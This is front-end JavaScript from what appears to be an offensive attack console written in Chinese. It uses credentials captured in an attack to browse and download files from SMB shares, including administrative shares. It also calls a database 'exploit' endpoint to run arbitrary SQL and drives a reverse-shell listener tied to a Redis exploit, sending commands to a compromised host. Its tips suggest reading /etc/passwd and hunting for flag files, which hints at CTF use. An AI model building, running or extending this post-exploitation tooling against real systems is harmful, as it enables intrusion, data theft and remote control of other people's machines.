  if (shares.length > 0) {
    shares.forEach(share => {
      const shareName = typeof share === 'string' ? share : share.name;
      // 跳过IPC$（不能浏览文件）
      if (shareName === 'IPC$') return;
      
      // 添加描述
      let desc = '';
      if (shareName === 'C$') desc = ' (系统盘)';
      else if (shareName === 'ADMIN$') desc = ' (管理共享)';
      else if (shareName === 'WorkShares') desc = ' (工作共享)';
      else if (shareName === 'Users') desc = ' (用户目录)';
      else if (shareName === 'Public') desc = ' (公共目录)';
      
      shareOptions += `<option value="${shareName}">${shareName}${desc}</option>`;
    });
  }
  
  // 如果没有检测到共享，使用默认列表
  if (!shareOptions) {
    shareOptions = `
      <option value="C$">C$ (系统盘)</option>
      <option value="D$">D$ (数据盘)</option>
      <option value="ADMIN$">ADMIN$ (管理共享)</option>
      <option value="Users">Users (用户目录)</option>
      <option value="Public">Public (公共目录)</option>
      <option value="WorkShares">WorkShares (工作共享)</option>
    `;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>📁 SMB文件浏览器 - ${creds.host}:${creds.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <div style="background: #1e293b; border-radius: 8px; padding: 15px; margin-bottom: 15px;">
          <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 15px;">
            <span style="color: #94a3b8;">共享:</span>
            <select id="smbCurrentShare" onchange="smbRefresh()" style="background: #0f172a; border: 1px solid #334155; color: white; padding: 8px; border-radius: 4px;">
              ${shareOptions}
            </select>
            <span style="color: #94a3b8;">路径:</span>
            <input type="text" id="smbCurrentPath" value="\\" readonly style="flex: 1; background: #0f172a; border: 1px solid #334155; color: white; padding: 8px; border-radius: 4px;" />
            <button class="btn btn-secondary" onclick="smbNavigate('\\\\')">🏠 根目录</button>
            <button class="btn btn-secondary" onclick="smbNavigate('..')">⬆️ 上级</button>
            <button class="btn btn-primary" onclick="smbRefresh()">🔄 刷新</button>
          </div>
          <div id="smbFileList" style="background: #0f172a; border-radius: 4px; padding: 15px; min-height: 400px; max-height: 500px; overflow-y: auto;">
            <div style="text-align: center; color: #94a3b8; padding: 20px;">
              加载中...
            </div>
          </div>
        </div>
        <div style="font-size: 12px; color: #94a3b8;">
          💡 提示: 点击文件夹进入，点击文件查看内容。检测到 ${shares.length} 个共享。
        </div>
      </div>
    </div>
  `;

  document.body.appendChild(modal);

  // 初始加载
  smbRefresh();
}
window.openSMBBrowser = openSMBBrowser;

// SMB导航
async function smbNavigate(path) {
  const currentPath = document.getElementById('smbCurrentPath');

  if (path === '..') {
    // 上级目录
    const parts = currentPath.value.split('\\').filter(p => p);
    parts.pop();
    path = '\\' + parts.join('\\');
  } else if (!path.startsWith('\\')) {
    // 相对路径
    let base = currentPath.value;
    if (!base.endsWith('\\')) base += '\\';
    path = base + path;
  }

  // 规范化路径
  path = path.replace(/\\+/g, '\\');
  if (!path.startsWith('\\')) path = '\\' + path;

  currentPath.value = path;
  await smbRefresh();
}
window.smbNavigate = smbNavigate;

// SMB刷新
async function smbRefresh() {
  const creds = window.lastAttackCredentials;
  const fileList = document.getElementById('smbFileList');
  const currentPath = document.getElementById('smbCurrentPath').value;
  const currentShare = document.getElementById('smbCurrentShare').value;

  fileList.innerHTML = '<div style="text-align: center; color: #94a3b8; padding: 20px;">加载中...</div>';

  try {
    const response = await fetch(`${API_BASE}/api/smb/list`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        username: creds.username,
        password: creds.password,
        share: currentShare,
        path: currentPath,
        timeout: 30
      })
    });

    const result = await response.json();

    if (result.success && result.files) {
      let html = '<div style="display: grid; gap: 8px;">';

      result.files.forEach(file => {
        const isDir = file.type === 'dir';
        const icon = isDir ? '📁' : '📄';
        const action = isDir ? `smbNavigate('${file.name}')` : `smbViewFile('${file.name}')`;

        html += `
          <div onclick="${action}" style="display: flex; align-items: center; gap: 10px; padding: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px; cursor: pointer; transition: all 0.2s;" onmouseover="this.style.background='rgba(168, 85, 247, 0.2)'" onmouseout="this.style.background='rgba(168, 85, 247, 0.1)'">
            <span style="font-size: 20px;">${icon}</span>
            <span style="flex: 1; font-family: monospace; color: white;">${escapeHtml(file.name)}</span>
            ${file.size ? `<span style="color: #94a3b8; font-size: 12px;">${formatFileSize(file.size)}</span>` : ''}
            ${!isDir ? `<button class="btn btn-small btn-secondary" onclick="event.stopPropagation(); smbDownloadFile('${file.name}')">⬇️ 下载</button>` : ''}
          </div>
        `;
      });

      html += '</div>';

      if (result.files.length === 0) {
        html = '<div style="text-align: center; color: #94a3b8; padding: 20px;">此目录为空</div>';
      }

      fileList.innerHTML = html;
    } else {
      // 显示错误信息和建议
      let errorHtml = `<div style="text-align: center; padding: 20px;">`;
      errorHtml += `<div style="color: #ef4444; font-size: 16px; margin-bottom: 15px;">❌ ${result.error || result.message}</div>`;
      
      if (result.suggestion) {
        errorHtml += `<div style="color: #fbbf24; font-size: 14px; margin-bottom: 10px;">💡 ${result.suggestion}</div>`;
      }
      
      if (result.available_shares && result.available_shares.length > 0) {
        errorHtml += `<div style="color: #94a3b8; font-size: 12px; margin-top: 15px;">可尝试的共享:</div>`;
        errorHtml += `<div style="display: flex; gap: 8px; justify-content: center; margin-top: 10px; flex-wrap: wrap;">`;
        result.available_shares.forEach(share => {
          errorHtml += `<button class="btn btn-small btn-secondary" onclick="document.getElementById('smbCurrentShare').value='${share}'; smbRefresh();">${share}</button>`;
        });
        errorHtml += `</div>`;
      }
      
      errorHtml += `</div>`;
      fileList.innerHTML = errorHtml;
    }
  } catch (error) {
    fileList.innerHTML = `<div style="text-align: center; color: #ef4444; padding: 20px;">加载失败: ${error.message}</div>`;
  }
}
window.smbRefresh = smbRefresh;

// SMB查看文件
async function smbViewFile(filename) {
  const creds = window.lastAttackCredentials;
  const currentPath = document.getElementById('smbCurrentPath').value;
  const currentShare = document.getElementById('smbCurrentShare').value;

  // 创建加载提示
  const loadingModal = document.createElement('div');
  loadingModal.className = 'modal active';
  loadingModal.innerHTML = `
    <div class="modal-content">
      <div style="padding: 40px; text-align: center;">
        <div style="font-size: 48px; margin-bottom: 20px;">📄</div>
        <div style="color: #94a3b8;">正在读取文件: ${escapeHtml(filename)}</div>
      </div>
    </div>
  `;
  document.body.appendChild(loadingModal);

  try {
    const response = await fetch(`${API_BASE}/api/smb/read`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        username: creds.username,
        password: creds.password,
        share: currentShare,
        path: currentPath,
        filename: filename,
        timeout: 30
      })
    });

    const result = await response.json();
    loadingModal.remove();

    if (result.success) {
      // 创建文件查看模态框
      const viewModal = document.createElement('div');
      viewModal.className = 'modal active';
      viewModal.innerHTML = `
        <div class="modal-content modal-large" style="max-width: 800px;">
          <div class="modal-header">
            <h2>📄 ${escapeHtml(filename)}</h2>
            <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
          </div>
          <div style="padding: 20px;">
            <div style="margin-bottom: 15px; padding: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px;">
              <strong>文件大小:</strong> ${formatFileSize(result.size)}
            </div>
            <pre style="background: #0f172a; padding: 15px; border-radius: 4px; max-height: 500px; overflow-y: auto; font-family: monospace; font-size: 12px; line-height: 1.5;">${escapeHtml(result.content)}</pre>
            <div style="margin-top: 15px; display: flex; gap: 10px;">
              <button class="btn btn-secondary" onclick="this.closest('.modal').remove()">关闭</button>
              <button class="btn btn-primary" onclick="smbDownloadFile('${filename}')">⬇️ 下载文件</button>
            </div>
          </div>
        </div>
      `;
      document.body.appendChild(viewModal);
    } else {
      alert(`读取文件失败: ${result.error || '未知错误'}`);
    }
  } catch (error) {
    loadingModal.remove();
    alert(`读取文件失败: ${error.message}`);
  }
}
window.smbViewFile = smbViewFile;

// SMB下载文件
async function smbDownloadFile(filename) {
  const creds = window.lastAttackCredentials;
  const currentPath = document.getElementById('smbCurrentPath').value;
  const currentShare = document.getElementById('smbCurrentShare').value;

  try {
    const response = await fetch(`${API_BASE}/api/smb/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        username: creds.username,
        password: creds.password,
        share: currentShare,
        path: currentPath,
        filename: filename,
        timeout: 30
      })
    });

    const result = await response.json();

    if (result.success) {
      // 解码base64并下载
      const binaryString = atob(result.content);
      const bytes = new Uint8Array(binaryString.length);
      for (let i = 0; i < binaryString.length; i++) {
        bytes[i] = binaryString.charCodeAt(i);
      }
      const blob = new Blob([bytes]);
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      a.download = filename;
      a.click();
      URL.revokeObjectURL(url);

      alert(`文件下载成功: ${filename}`);
    } else {
      alert(`下载失败: ${result.error || '未知错误'}`);
    }
  } catch (error) {
    alert(`下载失败: ${error.message}`);
  }
}
window.smbDownloadFile = smbDownloadFile;

// 格式化文件大小
function formatFileSize(bytes) {
  if (bytes < 1024) return bytes + ' B';
  if (bytes < 1024 * 1024) return (bytes / 1024).toFixed(1) + ' KB';
  if (bytes < 1024 * 1024 * 1024) return (bytes / (1024 * 1024)).toFixed(1) + ' MB';
  return (bytes / (1024 * 1024 * 1024)).toFixed(1) + ' GB';
}

// 打开数据库管理器
function openDatabaseManager(dbType) {
  const creds = window.lastAttackCredentials;
  if (!creds) {
    alert('无法获取凭据信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 1000px;">
      <div class="modal-header">
        <h2>🗄️ 数据库管理器 - ${dbType} (${creds.host}:${creds.port})</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <div style="display: grid; grid-template-columns: 250px 1fr; gap: 15px; height: 600px;">
          <!-- 左侧：数据库列表 -->
          <div style="background: #1e293b; border-radius: 8px; padding: 15px; overflow-y: auto;">
            <h3 style="color: white; font-size: 14px; margin-bottom: 10px;">数据库列表</h3>
            <div id="dbList" style="display: flex; flex-direction: column; gap: 5px;">
              <div style="text-align: center; color: #94a3b8; padding: 20px;">加载中...</div>
            </div>
          </div>
          
          <!-- 右侧：查询区域 -->
          <div style="background: #1e293b; border-radius: 8px; padding: 15px; display: flex; flex-direction: column;">
            <div style="margin-bottom: 15px;">
              <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">SQL查询:</label>
              <textarea id="sqlQuery" placeholder="输入SQL查询..." style="width: 100%; height: 120px; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px; font-family: 'Courier New', monospace; resize: vertical;"></textarea>
            </div>
            <div style="display: flex; gap: 10px; margin-bottom: 15px;">
              <button class="btn btn-primary" onclick="executeSQL('${dbType}')">▶️ 执行查询</button>
              <button class="btn btn-secondary" onclick="clearSQLResult()">清空结果</button>
            </div>
            <div style="flex: 1; background: #0f172a; border-radius: 4px; padding: 15px; overflow: auto;">
              <div id="sqlResult" style="color: #94a3b8; font-family: 'Courier New', monospace; font-size: 12px;">
                等待执行查询...
              </div>
            </div>
          </div>
        </div>
        <div style="margin-top: 10px; font-size: 12px; color: #94a3b8;">
          💡 提示: 点击数据库名称查看表列表，点击表名生成SELECT查询
        </div>
      </div>
    </div>
  `;

  document.body.appendChild(modal);

  // 加载数据库列表
  loadDatabaseList(dbType);
}
window.openDatabaseManager = openDatabaseManager;

// 加载数据库列表
async function loadDatabaseList(dbType) {
  const creds = window.lastAttackCredentials;
  const dbList = document.getElementById('dbList');

  try {
    const response = await fetch(`${API_BASE}/api/database/exploit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        db_type: dbType.toLowerCase(),
        username: creds.username,
        password: creds.password,
        timeout: 10
      })
    });

    const result = await response.json();

    if (result.success && result.databases) {
      let html = '';
      result.databases.forEach(db => {
        html += `
          <div onclick="selectDatabase('${db}', '${dbType}')" style="padding: 8px; background: rgba(59, 130, 246, 0.1); border-radius: 4px; cursor: pointer; color: white; font-size: 13px; transition: all 0.2s;" onmouseover="this.style.background='rgba(59, 130, 246, 0.2)'" onmouseout="this.style.background='rgba(59, 130, 246, 0.1)'">
            🗄️ ${escapeHtml(db)}
          </div>
        `;
      });
      dbList.innerHTML = html;
    } else {
      dbList.innerHTML = '<div style="text-align: center; color: #ef4444; padding: 20px;">加载失败</div>';
    }
  } catch (error) {
    dbList.innerHTML = `<div style="text-align: center; color: #ef4444; padding: 20px;">错误: ${error.message}</div>`;
  }
}
window.loadDatabaseList = loadDatabaseList;

// 选择数据库
function selectDatabase(dbName, dbType) {
  const sqlQuery = document.getElementById('sqlQuery');
  sqlQuery.value = `USE ${dbName};\nSHOW TABLES;`;

  alert(`已选择数据库: ${dbName}\n\n点击"执行查询"查看表列表`);
}
window.selectDatabase = selectDatabase;

// 执行SQL查询
async function executeSQL(dbType) {
  const creds = window.lastAttackCredentials;
  const sqlQuery = document.getElementById('sqlQuery').value.trim();
  const sqlResult = document.getElementById('sqlResult');

  if (!sqlQuery) {
    alert('请输入SQL查询');
    return;
  }

  sqlResult.innerHTML = '<div style="color: #fbbf24;">执行中...</div>';

  try {
    const response = await fetch(`${API_BASE}/api/database/query`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        db_type: dbType.toLowerCase(),
        username: creds.username,
        password: creds.password,
        query: sqlQuery,
        timeout: 10
      })
    });

    const result = await response.json();

    if (result.success) {
      // 显示结果
      if (result.rows && result.rows.length > 0) {
        let html = `<div style="color: #22c55e; margin-bottom: 10px;">✅ 查询成功 (${result.rows.length} 行)</div>`;
        html += '<div style="overflow-x: auto;"><table style="width: 100%; border-collapse: collapse; color: white;">';

        // 表头
        const columns = Object.keys(result.rows[0]);
        html += '<tr style="background: rgba(59, 130, 246, 0.2);">';
        columns.forEach(col => {
          html += `<th style="padding: 8px; border: 1px solid #334155; text-align: left;">${escapeHtml(col)}</th>`;
        });
        html += '</tr>';

        // 数据行
        result.rows.forEach(row => {
          html += '<tr>';
          columns.forEach(col => {
            html += `<td style="padding: 8px; border: 1px solid #334155;">${escapeHtml(String(row[col] || ''))}</td>`;
          });
          html += '</tr>';
        });

        html += '</table></div>';
        sqlResult.innerHTML = html;
      } else {
        sqlResult.innerHTML = '<div style="color: #22c55e;">✅ 查询成功 (无结果)</div>';
      }
    } else {
      sqlResult.innerHTML = `<div style="color: #ef4444;">❌ 查询失败: ${escapeHtml(result.error || result.message)}</div>`;
    }
  } catch (error) {
    sqlResult.innerHTML = `<div style="color: #ef4444;">❌ 执行失败: ${escapeHtml(error.message)}</div>`;
  }
}
window.executeSQL = executeSQL;

// 清空SQL结果
function clearSQLResult() {
  document.getElementById('sqlResult').innerHTML = '等待执行查询...';
}
window.clearSQLResult = clearSQLResult;


// ============ 反弹Shell监听器界面 ============

function openReverseShellListener(port, targetHost) {
  // 创建监听器模态框
  let modal = document.getElementById('reverseShellListenerModal');
  if (modal) {
    modal.remove();
  }
  
  modal = document.createElement('div');
  modal.id = 'reverseShellListenerModal';
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header" style="background: linear-gradient(135deg, #10b981 0%, #059669 100%);">
        <h2 style="color: white;">🎧 反弹Shell监听器 - 端口 ${port}</h2>
        <button class="btn-close" onclick="closeReverseShellListener(${port})" style="color: white;">×</button>
      </div>
      <div class="modal-body" style="background: #1e293b; padding: 20px;">
        <!-- 状态栏 -->
        <div style="background: rgba(16, 185, 129, 0.1); border-radius: 8px; padding: 15px; margin-bottom: 20px; border-left: 4px solid #10b981;">
          <div style="display: flex; justify-content: space-between; align-items: center;">
            <div>
              <div style="color: #10b981; font-weight: bold; margin-bottom: 5px;">✅ 监听器运行中</div>
              <div style="color: #94a3b8; font-size: 12px;">
                监听端口: ${port} | 目标主机: ${targetHost} | 等待连接...
              </div>
            </div>
            <div id="listenerStatus${port}" style="color: #fbbf24; font-size: 14px;">
              ⏳ 等待连接...
            </div>
          </div>
        </div>

        <!-- 命令输入 -->
        <div style="margin-bottom: 15px;">
          <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">Shell命令:</label>
          <div style="display: flex; gap: 10px;">
            <input type="text" id="listenerCommand${port}" placeholder="输入Shell命令 (如: ls, pwd, whoami)" 
                   style="flex: 1; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px; font-family: monospace;"
                   onkeypress="if(event.key==='Enter') sendListenerCommand(${port})" />
            <button class="btn btn-primary" onclick="sendListenerCommand(${port})">▶️ 执行</button>
            <button class="btn btn-secondary" onclick="clearListenerOutput(${port})">清空</button>
          </div>
        </div>

        <!-- 输出区域 -->
        <div style="background: #0f172a; border-radius: 8px; padding: 15px; min-height: 400px; max-height: 500px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #22c55e;">
          <div id="listenerOutput${port}">
            <div style="color: #94a3b8;">[${new Date().toLocaleTimeString()}] 🎧 监听器已启动</div>
            <div style="color: #94a3b8;">[${new Date().toLocaleTimeString()}] 监听端口: ${port}</div>
            <div style="color: #94a3b8;">[${new Date().toLocaleTimeString()}] 等待目标连接...</div>
            <div style="color: #fbbf24; margin-top: 10px;">[${new Date().toLocaleTimeString()}] 💡 提示: 定时任务每分钟执行一次，请耐心等待</div>
          </div>
        </div>

        <!-- 提示信息 -->
        <details style="margin-top: 15px;">
          <summary style="cursor: pointer; color: #94a3b8; font-size: 12px;">📖 使用说明</summary>
          <div style="margin-top: 10px; padding: 10px; background: rgba(0,0,0,0.2); border-radius: 4px; font-size: 11px; color: #94a3b8;">
            <strong>监听器功能:</strong><br>
            • 自动接收反弹Shell连接<br>
            • 实时显示Shell输出<br>
            • 支持发送命令到Shell<br>
            • 无需nc命令，内置实现<br>
            <br>
            <strong>常用命令:</strong><br>
            • pwd - 查看当前目录<br>
            • whoami - 查看当前用户<br>
            • ls -la - 列出文件<br>
            • cat /etc/passwd - 查看文件<br>
            • find / -name flag.txt - 查找flag<br>
          </div>
        </details>
      </div>
      <div class="form-actions">
        <button class="btn btn-danger" onclick="closeReverseShellListener(${port})">停止监听器</button>
      </div>
    </div>
  `;
  
  document.body.appendChild(modal);
  
  // 启动输出轮询
  startListenerOutputPolling(port);
  
  // 聚焦到命令输入框
  setTimeout(() => {
    const input = document.getElementById(`listenerCommand${port}`);
    if (input) input.focus();
  }, 100);
}
window.openReverseShellListener = openReverseShellListener;

// 轮询监听器输出
let listenerPollingIntervals = {};

function startListenerOutputPolling(port) {
  // 清除旧的轮询
  if (listenerPollingIntervals[port]) {
    clearInterval(listenerPollingIntervals[port]);
  }
  
  // 启动新的轮询（每秒更新一次）
  listenerPollingIntervals[port] = setInterval(async () => {
    try {
      const response = await fetch(`${API_BASE}/api/redis-exploit/listener/output/${port}`);
      const result = await response.json();
      
      if (result.success && result.output) {
        const outputDiv = document.getElementById(`listenerOutput${port}`);
        const statusDiv = document.getElementById(`listenerStatus${port}`);
        
        if (outputDiv) {
          // 更新输出
          outputDiv.innerHTML = result.output.map(entry => {
            const color = entry.is_shell_output ? '#22c55e' : '#94a3b8';
            return `<div style="color: ${color};">[${entry.timestamp}] ${escapeHtml(entry.message)}</div>`;
          }).join('');
          
          // 滚动到底部
          outputDiv.scrollTop = outputDiv.scrollHeight;
        }
        
        if (statusDiv) {
          // 检查是否已连接
          const hasConnection = result.output.some(e => e.message.includes('收到连接'));
          if (hasConnection) {
            statusDiv.textContent = '✅ 已连接';
            statusDiv.style.color = '#10b981';
          }
        }
      }
    } catch (error) {
      console.error('轮询监听器输出失败:', error);
    }
  }, 1000);
}

// 发送命令到监听器
async function sendListenerCommand(port) {
  const input = document.getElementById(`listenerCommand${port}`);
  const command = input.value.trim();
  
  if (!command) return;
  
  try {
    const response = await fetch(`${API_BASE}/api/redis-exploit/listener/command`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        port: port,
        command: command
      })
    });
    
    const result = await response.json();
    
    if (result.success) {
      // 清空输入框
      input.value = '';
      
      // 添加命令到输出（立即显示）
      const outputDiv = document.getElementById(`listenerOutput${port}`);
      if (outputDiv) {
        const timestamp = new Date().toLocaleTimeString();
        const commandLine = document.createElement('div');
        commandLine.style.color = '#3b82f6';
        commandLine.textContent = `[${timestamp}] > ${command}`;
        outputDiv.appendChild(commandLine);
        outputDiv.scrollTop = outputDiv.scrollHeight;
      }
    } else {
      alert(`发送命令失败: ${result.error}`);
    }
  } catch (error) {
    alert(`发送命令失败: ${error.message}`);
  }
}
window.sendListenerCommand = sendListenerCommand;

// 清空监听器输出
function clearListenerOutput(port) {
  const outputDiv = document.getElementById(`listenerOutput${port}`);
  if (outputDiv) {
    outputDiv.innerHTML = `
      <div style="color: #94a3b8;">[${new Date().toLocaleTimeString()}] 输出已清空</div>
    `;
  }
}
window.clearListenerOutput = clearListenerOutput;

// 关闭监听器
async function closeReverseShellListener(port) {
  // 停止轮询
  if (listenerPollingIntervals[port]) {
    clearInterval(listenerPollingIntervals[port]);
    delete listenerPollingIntervals[port];
  }
  
  // 停止监听器
  try {
    await fetch(`${API_BASE}/api/redis-exploit/listener/stop`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ port: port })
    });
  } catch (error) {
    console.error('停止监听器失败:', error);
  }
  
  // 关闭模态框
  const modal = document.getElementById('reverseShellListenerModal');
  if (modal) {
    modal.remove();
  }
}
window.closeReverseShellListener = closeReverseShellListener;
